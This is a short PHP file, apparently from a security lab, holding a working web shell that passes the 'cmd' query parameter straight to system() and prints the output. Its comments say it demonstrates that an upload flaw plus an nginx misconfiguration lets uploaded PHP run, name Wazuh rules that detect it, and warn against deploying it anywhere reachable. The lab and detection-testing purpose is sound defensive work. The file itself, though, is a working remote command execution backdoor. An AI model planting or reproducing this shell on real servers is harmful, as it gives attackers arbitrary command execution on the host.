<?php
// LAB WEB SHELL — isolated lab only. Proves that an uploaded .php executes on
// the server (the upload + nginx misconfiguration). Detected by Wazuh rules
// 100140 (file added to uploads) and 100141 (request with ?cmd=) -> 100142.
// Never deploy this anywhere reachable.
echo "WEBSHELL:";
system($_GET["cmd"] ?? "id");
